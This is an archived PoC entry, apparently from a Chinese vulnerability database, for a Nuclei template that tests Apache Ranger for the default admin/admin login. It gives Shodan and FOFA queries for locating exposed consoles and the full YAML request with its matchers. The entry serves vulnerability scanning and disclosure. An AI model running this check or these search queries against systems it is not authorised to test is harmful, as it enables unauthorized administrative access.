---
title: 'ranger-default-login: Apache Ranger - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Ranger
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/ranger-default-login.yaml
biupoc_url: https://poc.biu.life/ti/9SrtBDHubqMgiAxyQckpFNNB5Qsz04Mw8WAheh73KFeMZaswWZbHQecokmdJv05s2joUjXZKqZgbfcktM3aaP8k
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/ranger-default-login.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/ranger_default_login/
- https://s4e.io/tools/apache-ranger-default-login-scanner
- https://medium.com/@reetikaagrawal/apache-ranger-admin-audits-c0de3b0e1f07
- https://community.cloudera.com/t5/Support-Questions/Default-Password-for-Ranger-UI/m-p/387719
- https://stackoverflow.com/questions/56670237/what-is-the-default-ranger-admin-username-and-password-for-hortonworks-sandbox-h
- https://github.com/apache/ranger/blob/master/security-admin/src/main/resources/conf.dist/ranger-admin-default-site.xml
- https://docs.cloudera.com/runtime/7.3.1/security-ranger-authorization/topics/security-ranger-console-opening-and-closing.html
- https://ranger.apache.org/quick_start_guide.html
- https://guide.ncloud-docs.com/docs/en/hadoop-vpc-11
---

# ranger-default-login: Apache Ranger - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9SrtBDHubqMgiAxyQckpFNNB5Qsz04Mw8WAheh73KFeMZaswWZbHQecokmdJv05s2joUjXZKqZgbfcktM3aaP8k) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Ranger
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Ranger contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.shodan: http.title:"Ranger - Sign In"fofa: title="Ranger - Sign In"

## PoC

```yaml
id: ranger-default-login

info:
  name: Apache Ranger - Default Login
  author: For3stCo1d
  severity: high
  description: Apache Ranger contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://github.com/apache/ranger
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:apache:ranger:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: http.title:"Ranger - Sign In"
    product: ranger
    vendor: apache
  tags: apache,ranger,default-login,vuln

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        username={{user}}&password={{pass}}

    attack: pitchfork
    payloads:
      user:
        - admin
      pass:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"statusCode":200'
          - '"msgDesc":"Login Successful"'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402207235970850242f29dcfad5f7d3972673cd838f47456e57dfd65958aabe908d4e022004223d4a5f05154c45d46901eaab6a6c198d11b80f15e09307d22b55c5ce984d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ranger-default-login-apache-ranger-default-login.yaml`](../../pocs/2025/2025_ranger-default-login-apache-ranger-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/ranger-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/ranger-default-login.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/ranger_default_login/
- https://s4e.io/tools/apache-ranger-default-login-scanner
- https://medium.com/@reetikaagrawal/apache-ranger-admin-audits-c0de3b0e1f07
- https://community.cloudera.com/t5/Support-Questions/Default-Password-for-Ranger-UI/m-p/387719
- https://stackoverflow.com/questions/56670237/what-is-the-default-ranger-admin-username-and-password-for-hortonworks-sandbox-h
- https://github.com/apache/ranger/blob/master/security-admin/src/main/resources/conf.dist/ranger-admin-default-site.xml
- https://docs.cloudera.com/runtime/7.3.1/security-ranger-authorization/topics/security-ranger-console-opening-and-closing.html
- https://ranger.apache.org/quick_start_guide.html
- https://guide.ncloud-docs.com/docs/en/hadoop-vpc-11
